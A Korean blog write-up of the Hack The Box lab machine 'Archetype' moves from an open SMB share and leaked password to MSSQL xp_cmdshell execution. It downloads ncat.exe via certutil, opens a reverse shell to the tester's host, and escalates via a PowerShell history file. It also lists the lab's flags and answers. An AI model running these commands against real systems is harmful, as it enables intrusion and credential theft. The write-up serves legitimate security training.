---
title: "Archetype"
date: 2026-11-26 02:15:00 +0900
categories: ["Hack The Box", "Starting Point", "Tier 2 - Multi-Step Attacks and Privilege Escalation"]
tags: []
render_with_liquid: false
notion_id: "423eaafe-e12e-8036-87cf-ef6a016c0ba9"
notion_url: "https://app.notion.com/p/Archetype-423eaafee12e803687cfef6a016c0ba9"
notion_last_edited: "2026-12-30T16:44:00.000Z"
---

<div class="notion-page" markdown="1">

해당 문제는 HTB에서 라이트업 공개가 가능한 문제이므로 포스팅 합니다.

<div class="notion-blank"></div>

### 문제 개요 
{: id="문제-개요"}

Archetype은 잘못 설정된 Microsoft SQL 서버와 노출된 SMB 공유, 민감한 데이터 노출이 있는 매우 쉬운 윈도우 머신입니다. 노출된 SMB 공유는 인증 없이 접근할 수 있으며, 그 안에는 평문 자격 증명을 포함한 민감한 파일들이 존재할 수 있습니다. 이 자격 증명은 Impacket의 mssqlclient 도구를 통해 서비스 계정 사용자로서 MSSQL에 인증하는 데 사용할 수 있습니다. 그 후 xp\_cmdshell을 활성화하여 명령 실행을 가능하게 하고, 역방향 셸을 업로드 및 실행하여 호스트에 접근할 수 있습니다. 마지막으로, WinPeas를 이용해 취약점을 탐색하면 권한 상승에 필요한 비밀번호가 포함된 Powershell 히스토리 파일을 확인할 수 있습니다.

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK1
{: id="task1"}

> Which TCP port is hosting a database server?

![Snapzy\_2026-12-31\_00-03-36\_113](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-03-36_113.png){: w="1692" h="1203" }

<code>1433</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK2
{: id="task2"}

> What is the name of the non-Administrative share available over SMB?

```plaintext
smbclient -N -L //10.129.95.187
```

![Snapzy\_2026-12-31\_00-05-34\_423](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-05-34_423.png){: w="1046" h="428" }

ADMIN\$, C\$, IPC\$ 는 윈도우에서 기본적으로 제공하는 관리 공유들이므로 비관리 공유는 backups 이다. 

<code>backups</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK3
{: id="task3"}

> What is the password identified in the file on the SMB share?

![Snapzy\_2026-12-31\_00-08-13\_801](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-08-13_801.png){: w="1661" h="355" }

backups에 접근하여 해당 파일을 열어보면 다음과 같은 내용들이 존재한다. 

![Snapzy\_2026-12-31\_00-08-41\_662](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-08-41_662.png){: w="1691" h="752" }

그리고 다운로드 받은 파일에서 패스워드를 확인할 수 있다. 

<code>M3g4c0rp123</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK4
{: id="task4"}

> What script from Impacket collection can be used in order to establish an authenticated connection to a Microsoft SQL Server?

<code>mssqlclient.py</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK5
{: id="task5"}

> What extended stored procedure of Microsoft SQL Server can be used in order to spawn a Windows command shell?

Microsoft SQL Server는 SQL을 확장한 언어인 <strong>T-SQL</strong>을 지원한다. <strong>저장 프로시저</strong>는 하나 이상의 SQL 문을 이름이 있는 실행 단위로 저장해 두고 호출할 수 있도록 하는 기능이다.

그중 xp\_cmdshell은 Windows 명령 셸을 실행하여 운영체제 명령어를 수행할 수 있는 확장 저장 프로시저이다. 사용하려면 해당 기능이 활성화되어 있어야 하며, 실행에 필요한 권한도 있어야 한다.

<code>xp_cmdshell</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK6
{: id="task6"}

> What script can be used in order to search possible paths to escalate privileges on Windows hosts?

<code>winpeas</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK7
{: id="task7"}

> What file contains the administrator&#x27;s password?

```plaintext
impacket-mssqlclient 'ARCHETYPE/sql_svc:M3g4c0rp123@10.129.95.187' -windows-auth
```

![Snapzy\_2026-12-31\_00-56-56\_831](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-56-56_831.png){: w="1519" h="396" }

노출된 자격 증명으로 SQL Server에 로그인했다

![Snapzy\_2026-12-31\_00-58-13\_267](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_00-58-13_267.png){: w="1247" h="232" }

그리고 확장 저장 프로시저를 사용하여 whoami로 명령어 실행이 가능한지 확인하였고 정상적으로 되는것을 확인함. 

<div class="notion-blank"></div>

#### 리버스 쉘 획득 
{: id="리버스-쉘-획득"}

ncat.exe 를 활용하여 리버스 쉘을 얻어보자. 

```plaintext
wget https://nmap.org/dist/ncat-portable-5.59BETA1.zip
unzip -j ncat-portable-5.59BETA1.zip '*ncat.exe'
ls -l ncat.exe
```

또한 파일 다운로드를 위한 서버를 하나 실행해준다.

```plaintext
python3 -m http.server 8000 --bind 0.0.0.0
```

해당 바이너리를 타겟에 다운로드하여 우리쪽 서버로 연결을 맺을 것이다. 다운로드 후 리스닝 서버를 올려주고 타겟으로 ncat.exe를 다운로드 해준다. 

```plaintext
nc -lvnp 4444
```

```plaintext
xp_cmdshell certutil -urlcache -split -f http://10.10.15.216:8000/ncat.exe C:\Users\Public\ncat.exe
```

이후 타겟에서 해당 명령어를 실행해주면 쉘을 얻을 수 있다. 

```plaintext
xp_cmdshell C:\Users\Public\ncat.exe -e cmd.exe 10.10.15.216 4444
```

![Snapzy\_2026-12-31\_01-16-19\_863](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-16-19_863.png){: w="1396" h="402" }

<div class="notion-blank"></div>

#### winpeas 실행 
{: id="winpeas-실행"}

내 머신에서 winPEASx64.exe를 ncat.exe가 존재하는 디렉터리에 두고 다시 실행해준다.

```plaintext
certutil -urlcache -split -f http://10.10.15.216:8000/winPEASx64.exe C:\Users\Public\winPEASx64.exe
```

![Snapzy\_2026-12-31\_01-19-52\_043](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-19-52_043.png){: w="1657" h="603" }

이제 해당 프로그램을 실행해보면 다음과 같은 결과가 나온다. PS history file 이 다음과 같은 경로에 존재함. 

![Snapzy\_2026-12-31\_01-28-44\_061](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-28-44_061.png){: w="1742" h="492" }

<strong><code>ConsoleHost_history.txt</code></strong>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK8
{: id="task8"}

> submit the flag located on the sql\_svc user’s desktop.

![Snapzy\_2026-12-31\_01-32-00\_613](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-32-00_613.png){: w="853" h="211" }

<code>3e7b102e78218e935bf3f4951fec21a3</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### TASK9
{: id="task9"}

> Submit the flag located on the administrator&#x27;s desktop.

```plaintext
type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![Snapzy\_2026-12-31\_01-32-52\_519](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-32-52_519.png){: w="1698" h="321" }

SMB 접속에 사용할 수 있는 관리자 계정을 얻었다. 

```plaintext
smbclient '//10.129.95.187/C$' -U 'ARCHETYPE/administrator'
```

![Snapzy\_2026-12-31\_01-34-57\_539](/assets/img/notion/423eaafee12e803687cfef6a016c0ba9/Snapzy_2026-12-31_01-34-57_539.png){: w="1677" h="520" }

<code>b91ccec3305e98240082d4474b848528</code>

<div class="notion-blank"></div>

</div>
